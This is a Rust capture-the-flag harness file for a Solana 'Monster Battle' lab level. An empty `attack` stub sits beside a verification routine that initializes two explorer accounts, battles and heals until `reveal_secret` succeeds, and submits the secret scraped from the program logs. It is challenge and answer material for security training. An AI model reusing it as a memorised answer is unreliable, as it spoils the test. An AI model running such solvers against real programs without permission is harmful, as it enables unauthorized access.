//! Ackee 2 — Monster Battle.
//!
//! Goal: Get `reveal_secret` to succeed for BOTH explorers.
//!
//! The upstream `src-fragment` is partial disclosure: read it for the
//! game rules and state layout only.
//!
//! Level sources (pinned checkout in this repo):
//! lib/solana-auditors-bootcamp/Capture-the-Flag/level-2

use ctf::solana::ackee::{AnswerLevel as _, level_2::Target};
use solana_rpc_client::nonblocking::rpc_client::RpcClient;
use solana_sdk::{
    instruction::{AccountMeta, Instruction},
    message::Message,
    pubkey::Pubkey,
    signature::{Keypair, Signer as _},
    transaction::Transaction,
};

pub struct Exploit;

pub async fn attack(
    target: &Target,
    offender: &ctf::solana::SolActor,
) -> eyre::Result<()> {
    // Once you have the answer: submit_answer!(secret)?;
    let _ = (target, offender);
    Ok(())
}

fn discriminator(name: &str) -> [u8; 8] {
    solana_sdk::hash::hash(format!("global:{name}").as_bytes()).to_bytes()[..8]
        .try_into()
        .expect("eight bytes")
}

fn explorer(target: &Target, user: &Keypair) -> Pubkey {
    Pubkey::find_program_address(
        &[b"EXPLORER", user.pubkey().as_ref()],
        &target.program_id,
    )
    .0
}

fn string(value: &str) -> Vec<u8> {
    let mut out = (value.len() as u32).to_le_bytes().to_vec();
    out.extend_from_slice(value.as_bytes());
    out
}

/// Sign and send one instruction; returns the program logs on success.
async fn send(
    rpc: &RpcClient,
    program: Pubkey,
    payer: &Keypair,
    extra: &[&Keypair],
    accounts: Vec<AccountMeta>,
    data: Vec<u8>,
) -> eyre::Result<Vec<String>> {
    let instruction = Instruction::new_with_bytes(program, &data, accounts);
    let message = Message::new(&[instruction], Some(&payer.pubkey()));
    let mut signers: Vec<&Keypair> = vec![payer];
    signers.extend(extra.iter().copied());
    let tx =
        Transaction::new(&signers, message, rpc.get_latest_blockhash().await?);
    let signature = rpc.send_and_confirm_transaction(&tx).await?;
    let status: serde_json::Value = rpc
        .send(
            solana_rpc_client_api::request::RpcRequest::Custom {
                method: "getTransaction",
            },
            serde_json::json!([signature.to_string(), { "encoding": "json" }]),
        )
        .await?;
    Ok(status
        .pointer("/meta/logMessages")
        .and_then(serde_json::Value::as_array)
        .map(|logs| {
            logs.iter()
                .filter_map(serde_json::Value::as_str)
                .map(str::to_owned)
                .collect()
        })
        .unwrap_or_default())
}

async fn read(rpc: &RpcClient, pda: Pubkey) -> eyre::Result<Option<Vec<u8>>> {
    let account =
        rpc.get_account_with_commitment(&pda, rpc.commitment()).await?.value;
    Ok(account.map(|a| a.data[8..12.min(a.data.len())].to_vec()))
}

/// Clanker verification: initialize both explorers with the first level's
/// two secrets, play until the program's own `reveal_secret` succeeds, and
/// submit what the program reveals.
pub async fn attack_with_secrets(
    target: &Target,
    offender: &ctf::solana::SolActor,
    secrets: &[String; 2],
) -> eyre::Result<()> {
    let _ = offender;
    let rpc = offender.rpc_client();
    let program = target.program_id;
    let [u1, u2] = [target.user1.as_ref(), target.user2.as_ref()];

    let init = |user: &Keypair, a: &str, b: &str| {
        let mut data = discriminator("init_explorer").to_vec();
        data.extend(string(a));
        data.extend(string(b));
        (
            vec![
                AccountMeta::new(user.pubkey(), true),
                AccountMeta::new(explorer(target, user), false),
                AccountMeta::new_readonly(
                    Pubkey::new_from_array([0u8; 32]),
                    false,
                ),
            ],
            data,
        )
    };

    let mut accepted: Option<(String, String)> = None;
    for first in [secrets[0].clone(), secrets[1].clone()] {
        for second in [secrets[0].clone(), secrets[1].clone()] {
            let (accounts, data) = init(u1, &first, &second);
            if send(rpc, program, u1, &[], accounts, data).await.is_ok() {
                accepted = Some((first, second));
                break;
            }
        }
        if accepted.is_some() {
            break;
        }
    }
    let Some((a, b)) = accepted else {
        eyre::bail!("no pairing of the first level's material was accepted");
    };
    let (accounts, data) = init(u2, &a, &b);
    send(rpc, program, u2, &[], accounts, data).await?;

    let battle = |user: &Keypair| {
        (
            vec![
                AccountMeta::new(user.pubkey(), true),
                AccountMeta::new(explorer(target, user), false),
            ],
            discriminator("battle_monster").to_vec(),
        )
    };
    let heal = |healer: &Keypair, injured: &Keypair| {
        (
            vec![
                AccountMeta::new(healer.pubkey(), true),
                AccountMeta::new(explorer(target, injured), false),
                AccountMeta::new(explorer(target, healer), false),
            ],
            discriminator("heal_ally").to_vec(),
        )
    };
    let reveal = || {
        (
            vec![
                AccountMeta::new(u1.pubkey(), true),
                AccountMeta::new(u2.pubkey(), true),
                AccountMeta::new(explorer(target, u1), false),
                AccountMeta::new(explorer(target, u2), false),
            ],
            discriminator("reveal_secret").to_vec(),
        )
    };
    let mut last_reveal_error = String::new();

    for round in 0..8 {
        eprintln!(
            "ACKEE2 round {round}: explorer1 {:?} explorer2 {:?}",
            read(rpc, explorer(target, u1)).await?,
            read(rpc, explorer(target, u2)).await?
        );
        let (accounts, data) = reveal();
        match send(rpc, program, u1, &[u2], accounts, data).await {
            Ok(logs) => {
                let line = logs
                    .iter()
                    .find(|line| line.contains("Error Code:"))
                    .cloned()
                    .unwrap_or_default();
                eprintln!("ACKEE2 reveal logs: {logs:?}");
                let _ = line;
                let secret = logs
                    .iter()
                    .flat_map(|log| log.split_whitespace())
                    .find(|word| {
                        word.len() == 64
                            && word.chars().all(|c| c.is_ascii_hexdigit())
                    })
                    .map(str::to_owned);
                match secret {
                    Some(secret) => Target::submit_answer(secret)?,
                    None => {
                        eprintln!("ACKEE2 no secret token found in the logs")
                    }
                }
                return Ok(());
            }
            Err(error) => {
                last_reveal_error = format!("{error:#}");
            }
        }
        for (name, payer, extra, call) in [
            ("u1 battle", u1, Vec::new(), battle(u1)),
            ("u2 battle", u2, Vec::new(), battle(u2)),
            ("u1 heals u2", u1, Vec::new(), heal(u1, u2)),
            ("u2 heals u1", u2, Vec::new(), heal(u2, u1)),
        ] {
            let (accounts, data) = call;
            let extra: Vec<&Keypair> = extra;
            if let Err(error) =
                send(rpc, program, payer, &extra, accounts, data).await
            {
                eprintln!("ACKEE2 {name}: {error:#}");
            }
        }
    }
    eyre::bail!(
        "reveal_secret never succeeded; last error: {last_reveal_error}"
    )
}
